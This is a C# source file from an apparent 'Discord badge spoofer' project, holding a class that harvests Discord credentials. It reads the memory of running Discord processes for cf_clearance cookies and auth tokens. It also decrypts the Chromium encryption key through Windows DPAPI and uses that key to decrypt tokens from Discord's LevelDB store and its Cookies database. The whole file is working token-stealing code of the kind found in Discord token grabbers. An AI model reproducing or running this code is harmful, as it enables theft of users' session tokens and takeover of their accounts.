using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;
using System.Text.Json;

namespace FoulzDiscordBadgeSpoofer.Engine;

public static class DiscordCookieProvider
{

    private static readonly byte[] SetNeedle = Encoding.ASCII.GetBytes("set-cookie: cf_clearance=");
    private static readonly byte[] Needle    = Encoding.ASCII.GetBytes("cf_clearance=");

    private static readonly byte[] TokenNeedle = Encoding.ASCII.GetBytes("\"token\":\"");

    public static string ExtractCfClearanceValue(string raw)
    {
        var value  = raw.Trim();
        var marker = value.IndexOf("cf_clearance=", StringComparison.OrdinalIgnoreCase);
        if (marker < 0) return value;

        value = value[(marker + "cf_clearance=".Length)..];
        var end = value.IndexOf(';');
        if (end >= 0) value = value[..end];
        return value.Trim();
    }

    public static string? TryGetCfClearance()
    {

        var pinned = ScienceState.Load().PinnedCfClearance;
        if (!string.IsNullOrEmpty(pinned)) return pinned;

        var candidates = GetCfClearanceCandidates();
        return candidates.Count > 0 ? EnsurePinned(candidates[0]) : null;
    }

    public static Task<string?> TryGetCfClearanceAsync()
    {
        var pinned = ScienceState.Load().PinnedCfClearance;
        if (!string.IsNullOrEmpty(pinned)) return Task.FromResult<string?>(pinned);

        return Task.Run(() =>
        {
            var candidates = GetCfClearanceCandidates();
            return candidates.Count > 0 ? EnsurePinned(candidates[0]) : null;
        });
    }

    public static Task<List<string>> GetCfClearanceCandidatesForClaimAsync()
    {
        var pinned = ScienceState.Load().PinnedCfClearance;
        return Task.Run(() =>
        {
            var candidates = GetCfClearanceCandidates();
            if (string.IsNullOrEmpty(pinned) && candidates.Count > 0)
                pinned = EnsurePinned(candidates[0]);
            if (!string.IsNullOrEmpty(pinned))
            {
                candidates.Remove(pinned);
                candidates.Insert(0, pinned);
            }
            return candidates;
        });
    }

    public static string EnsurePinned(string value)
    {
        var state = ScienceState.Load();
        if (!string.IsNullOrEmpty(state.PinnedCfClearance)) return state.PinnedCfClearance;
        state.PinnedCfClearance = value;
        state.Save();
        return value;
    }

    public static List<string> GetCfClearanceCandidates()
    {
        var setHits    = new List<string>();
        var cookieHits = new List<string>();

        foreach (var proc in TargetProcesses())
        {
            try
            {
                var h = OpenProcess(PROCESS_VM_READ | PROCESS_QUERY_INFORMATION, false, (uint)proc.Id);
                if (h == IntPtr.Zero) continue;
                try
                {
                    ScanRegions(h, buf =>
                    {
                        FindAll(buf, SetNeedle, (byte)';', 10, setHits);
                        FindAll(buf, Needle,    (byte)';', 10, cookieHits);
                    });
                }
                finally { CloseHandle(h); }
            }
            catch { }
        }

        var fileHits = DecryptCfClearanceFromFile();

        var result = new List<string>();
        foreach (var v in setHits)    if (!result.Contains(v)) result.Add(v);
        foreach (var v in fileHits)   if (!result.Contains(v)) result.Add(v);
        foreach (var v in cookieHits) if (!result.Contains(v)) result.Add(v);
        result = DropPrefixDuplicates(result);
        return result.Count > 8 ? result.GetRange(0, 8) : result;
    }

    public static List<string> GetTokenCandidates()
    {
        var hits = new List<string>();

        foreach (var proc in TargetProcesses())
        {
            try
            {
                var h = OpenProcess(PROCESS_VM_READ | PROCESS_QUERY_INFORMATION, false, (uint)proc.Id);
                if (h == IntPtr.Zero) continue;
                try { ScanRegions(h, buf => FindAllTokenJson(buf, hits)); }
                finally { CloseHandle(h); }
            }
            catch { }
        }

        var result = new List<string>();
        foreach (var v in hits) if (!result.Contains(v)) result.Add(v);
        result = DropPrefixDuplicates(result);
        return result.Count > 8 ? result.GetRange(0, 8) : result;
    }

    private static readonly byte[] TokenMarker = Encoding.ASCII.GetBytes("dQw4w9WgXcQ:");

    public static List<string> DecryptTokensFromLevelDb()
    {
        var found = new List<string>();
        try
        {
            var key = GetAesKey();
            if (key is not { Length: 32 }) return found;

            var directory = AppPaths.DiscordLevelDb;
            if (!Directory.Exists(directory)) return found;

            var logFiles = Directory.EnumerateFiles(directory, "*.log", SearchOption.TopDirectoryOnly)
                .OrderByDescending(f => { try { return File.GetLastWriteTimeUtc(f); } catch { return DateTime.MinValue; } })
                .ToList();
            var ldbFiles = Directory.EnumerateFiles(directory, "*.ldb", SearchOption.TopDirectoryOnly).ToList();

            if (logFiles.Count > 0)
            {
                var activeHits = new List<string>();
                DecryptAllTokensFromFile(logFiles[0], key, activeHits);
                if (activeHits.Count > 0)
                {
                    found.Add(activeHits[^1]);
                    for (var i = activeHits.Count - 2; i >= 0; i--)
                        if (!found.Contains(activeHits[i])) found.Add(activeHits[i]);
                }

                for (var i = 1; i < logFiles.Count; i++)
                {
                    var hits = new List<string>();
                    DecryptAllTokensFromFile(logFiles[i], key, hits);
                    foreach (var v in hits) if (!found.Contains(v)) found.Add(v);
                }
            }

            foreach (var file in ldbFiles)
            {
                var hits = new List<string>();
                DecryptAllTokensFromFile(file, key, hits);
                foreach (var v in hits) if (!found.Contains(v)) found.Add(v);
            }
        }
        catch { }
        return found;
    }

    private static void DecryptAllTokensFromFile(string file, byte[] key, List<string> into)
    {
        byte[] data;
        try { data = File.ReadAllBytes(file); } catch { return; }

        var pos = 0;
        while ((pos = IndexOf(data, TokenMarker, pos)) >= 0)
        {
            var start = pos + TokenMarker.Length;
            var end   = start;
            while (end < data.Length && IsBase64Byte(data[end])) end++;

            if (end > start)
            {
                var blob = TryBase64Decode(data, start, end - start);
                var token = blob is not null ? Decrypt(key, blob) : null;
                if (token is not null && token.Split('.').Length == 3 &&
                    token.Length is >= 50 and <= 100 && !into.Contains(token))
                    into.Add(token);
            }

            pos = Math.Max(end, pos + 1);
        }
    }

    private static bool IsBase64Byte(byte b) =>
        (b >= (byte)'A' && b <= (byte)'Z') || (b >= (byte)'a' && b <= (byte)'z') ||
        (b >= (byte)'0' && b <= (byte)'9') ||
        b == (byte)'+' || b == (byte)'/' || b == (byte)'-' || b == (byte)'_' || b == (byte)'=';

    private static byte[]? TryBase64Decode(byte[] data, int start, int length)
    {
        try
        {
            var s   = Encoding.ASCII.GetString(data, start, length).Replace('-', '+').Replace('_', '/');
            var pad = (4 - s.Length % 4) % 4;
            if (pad > 0) s += new string('=', pad);
            return Convert.FromBase64String(s);
        }
        catch { return null; }
    }

    public static List<string> DropPrefixDuplicates(List<string> values)
    {
        var result = new List<string>();
        foreach (var v in values)
        {
            if (values.Any(other => other.Length > v.Length && other.StartsWith(v, StringComparison.Ordinal)))
                continue;
            if (!result.Contains(v)) result.Add(v);
        }
        return result;
    }

    private static IEnumerable<Process> TargetProcesses()
    {
        var all = Process.GetProcessesByName("Discord");
        var pid = DiscordTokenProvider.SelectedProcessId;
        if (pid is int id)
        {
            var ordered = all.OrderByDescending(p => p.Id == id).ToList();
            return ordered;
        }
        return all;
    }

    private static void ScanRegions(IntPtr hProc, Action<byte[]> onRegion)
    {
        nint addr    = 0;
        var  mbiSize = (nint)Marshal.SizeOf<MEMORY_BASIC_INFORMATION>();

        while (VirtualQueryEx(hProc, addr, out var mbi, mbiSize) == mbiSize)
        {
            if (mbi.State == MEM_COMMIT &&
                mbi.Type  == MEM_PRIVATE &&
                (mbi.Protect & (PAGE_NOACCESS | PAGE_GUARD)) == 0 &&
                mbi.RegionSize is > 0 and <= 20 * 1024 * 1024)
            {
                var buf = new byte[(int)mbi.RegionSize];
                if (ReadProcessMemory(hProc, mbi.BaseAddress, buf, (nint)buf.Length, out _))
                    onRegion(buf);
            }

            var next = unchecked(mbi.BaseAddress + mbi.RegionSize);
            if (next <= addr) break;
            addr = next;
        }
    }

    private static void FindAll(byte[] buf, byte[] needle, byte stopChar, int minLen, List<string> into)
    {
        var start = 0;
        while (true)
        {
            var idx = IndexOf(buf, needle, start);
            if (idx < 0) break;

            var vStart = idx + needle.Length;
            var vEnd   = vStart;
            while (vEnd < buf.Length && buf[vEnd] > 0x20 && buf[vEnd] < 0x7F && buf[vEnd] != stopChar)
                vEnd++;

            if (vEnd - vStart > minLen)
            {
                var val = Encoding.ASCII.GetString(buf, vStart, vEnd - vStart);
                if (val.All(c => char.IsAsciiLetterOrDigit(c) || c == '_' || c == '-' || c == '.'))
                    into.Add(val);
            }

            start = idx + 1;
        }
    }

    private static void FindAllTokenJson(byte[] buf, List<string> into)
    {
        var start = 0;
        while (true)
        {
            var idx = IndexOf(buf, TokenNeedle, start);
            if (idx < 0) break;

            var vStart = idx + TokenNeedle.Length;
            var vEnd   = vStart;
            while (vEnd < buf.Length && buf[vEnd] != (byte)'"' && buf[vEnd] > 0x20 && buf[vEnd] < 0x7F)
                vEnd++;

            if (vEnd < buf.Length && buf[vEnd] == (byte)'"' && vEnd - vStart >= 50)
            {
                var val = Encoding.ASCII.GetString(buf, vStart, vEnd - vStart);
                if (val.Length <= 100 && val.Split('.').Length == 3 &&
                    val.All(c => char.IsAsciiLetterOrDigit(c) || c == '_' || c == '-' || c == '.'))
                    into.Add(val);
            }

            start = idx + 1;
        }
    }

    public static bool CanReadLocalData() =>
        DecryptCfClearanceFromFile().Count > 0 || Directory.Exists(AppPaths.DiscordLevelDb);

    public static List<string> DecryptCfClearanceFromFile()
    {
        var found = new List<string>();
        try
        {
            var key = GetAesKey();
            if (key is not { Length: 32 }) return found;

            var cookieDb = Path.Combine(AppPaths.DiscordRoot, "Network", "Cookies");
            if (!File.Exists(cookieDb)) return found;

            var tmp = Path.Combine(Path.GetTempPath(), $"fgvf_{Guid.NewGuid():N}.db");
            try
            {
                using (var src = new FileStream(cookieDb, FileMode.Open, FileAccess.Read,
                           FileShare.ReadWrite | FileShare.Delete))
                using (var dst = new FileStream(tmp, FileMode.Create, FileAccess.Write, FileShare.None))
                    src.CopyTo(dst);

                var wal = cookieDb + "-wal";
                if (File.Exists(wal))
                    try { File.Copy(wal, tmp + "-wal", overwrite: true); } catch { }

                var walHits = new List<string>();
                FindAllAndDecrypt(tmp + "-wal", key, walHits);
                if (walHits.Count > 0)
                {
                    found.Add(walHits[^1]);
                    for (var i = walHits.Count - 2; i >= 0; i--)
                        if (!found.Contains(walHits[i])) found.Add(walHits[i]);
                }

                var dbHits = new List<string>();
                FindAllAndDecrypt(tmp, key, dbHits);
                foreach (var v in dbHits)
                    if (!found.Contains(v)) found.Add(v);
            }
            finally
            {
                TryDelete(tmp);
                TryDelete(tmp + "-wal");
            }
        }
        catch { }
        return found;
    }

    private static byte[]? GetAesKey()
    {
        try
        {
            var localState = Path.Combine(AppPaths.DiscordRoot, "Local State");
            if (!File.Exists(localState)) return null;
            var json = File.ReadAllText(localState, Encoding.UTF8);
            using var doc = JsonDocument.Parse(json);
            if (!doc.RootElement.TryGetProperty("os_crypt", out var crypt)) return null;
            if (!crypt.TryGetProperty("encrypted_key", out var el)) return null;
            var b64 = el.GetString();
            if (b64 is null) return null;
            var enc = Convert.FromBase64String(b64);
            if (enc.Length <= 5) return null;
            return DpapiDecrypt(enc[5..]);
        }
        catch { return null; }
    }

    private static void FindAllAndDecrypt(string path, byte[] key, List<string> into)
    {
        if (!File.Exists(path)) return;
        byte[] data;
        try { data = File.ReadAllBytes(path); } catch { return; }

        var nameNeedle = Encoding.ASCII.GetBytes("cf_clearance");
        var pos = 0;
        while ((pos = IndexOf(data, nameNeedle, pos)) >= 0)
        {

            var searchEnd = Math.Min(pos + nameNeedle.Length + 300, data.Length - 3);
            for (var v = pos + nameNeedle.Length; v <= searchEnd - 2; v++)
            {
                if (data[v] == 0x76 && data[v + 1] == 0x31 && data[v + 2] == 0x30)
                {
                    var maxLen = Math.Min(600, data.Length - v);
                    if (maxLen >= 31)
                    {
                        var r = Decrypt(key, data[v..(v + maxLen)]);
                        if (r is not null && !into.Contains(r)) into.Add(r);
                    }
                    break;
                }
            }
            pos += nameNeedle.Length;
        }
    }

    private static string? Decrypt(byte[] key, byte[] blob)
    {

        if (blob.Length < 31) return null;
        var nonce     = blob[3..15];
        var maxCipher = blob.Length - 31;

        using var aes = new AesGcm(key, tagSizeInBytes: 16);
        for (var cLen = maxCipher; cLen >= 1; cLen--)
        {
            try
            {
                var plaintext = new byte[cLen];
                aes.Decrypt(nonce, blob[15..(15 + cLen)], blob[(15 + cLen)..(31 + cLen)], plaintext);
                var text = Encoding.UTF8.GetString(plaintext);
                if (text.Length > 10 && text.All(c => c > 0x20 && c < 0x7F))
                    return text;
            }
            catch { }
        }
        return null;
    }

    private static int IndexOf(byte[] hay, byte[] needle, int start = 0)
    {
        var limit = hay.Length - needle.Length;
        for (var i = start; i <= limit; i++)
        {
            var ok = true;
            for (var j = 0; j < needle.Length; j++)
                if (hay[i + j] != needle[j]) { ok = false; break; }
            if (ok) return i;
        }
        return -1;
    }

    private static void TryDelete(string path)
    {
        try { File.Delete(path); } catch { }
    }

    private static byte[]? DpapiDecrypt(byte[] data)
    {
        var blob = new DataBlob { cbData = (uint)data.Length };
        var handle = GCHandle.Alloc(data, GCHandleType.Pinned);
        try
        {
            blob.pbData = handle.AddrOfPinnedObject();
            DataBlob result = default;
            if (!CryptUnprotectData(ref blob, nint.Zero, nint.Zero, nint.Zero, nint.Zero, 0, ref result)) return null;
            var bytes = new byte[result.cbData];
            Marshal.Copy(result.pbData, bytes, 0, bytes.Length);
            LocalFree(result.pbData);
            return bytes;
        }
        finally { handle.Free(); }
    }

    [DllImport("crypt32.dll", SetLastError = true)]
    private static extern bool CryptUnprotectData(
        ref DataBlob pDataIn,
        nint ppszDataDescr,
        nint pOptionalEntropy, nint pvReserved, nint pPromptStruct,
        uint dwFlags, ref DataBlob pDataOut);

    [DllImport("kernel32.dll")]
    private static extern nint LocalFree(nint hMem);

    [StructLayout(LayoutKind.Sequential)]
    private struct DataBlob { public uint cbData; public nint pbData; }

    private const uint PROCESS_VM_READ          = 0x0010;
    private const uint PROCESS_QUERY_INFORMATION = 0x0400;
    private const uint MEM_COMMIT  = 0x1000;
    private const uint MEM_PRIVATE = 0x20000;
    private const uint PAGE_NOACCESS = 0x01;
    private const uint PAGE_GUARD    = 0x100;

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern IntPtr OpenProcess(uint dwAccess, bool bInheritHandle, uint dwProcessId);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool CloseHandle(IntPtr hObject);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern nint VirtualQueryEx(IntPtr hProcess, nint lpAddress,
        out MEMORY_BASIC_INFORMATION lpBuffer, nint dwLength);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool ReadProcessMemory(IntPtr hProcess, nint lpBaseAddress,
        byte[] lpBuffer, nint nSize, out nint lpNumberOfBytesRead);

    [StructLayout(LayoutKind.Sequential)]
    private struct MEMORY_BASIC_INFORMATION
    {
        public nint  BaseAddress;
        public nint  AllocationBase;
        public uint  AllocationProtect;
        private ushort _partitionId;
        private ushort _pad1;
        public nint  RegionSize;
        public uint  State;
        public uint  Protect;
        public uint  Type;
        private uint _pad2;
    }
}
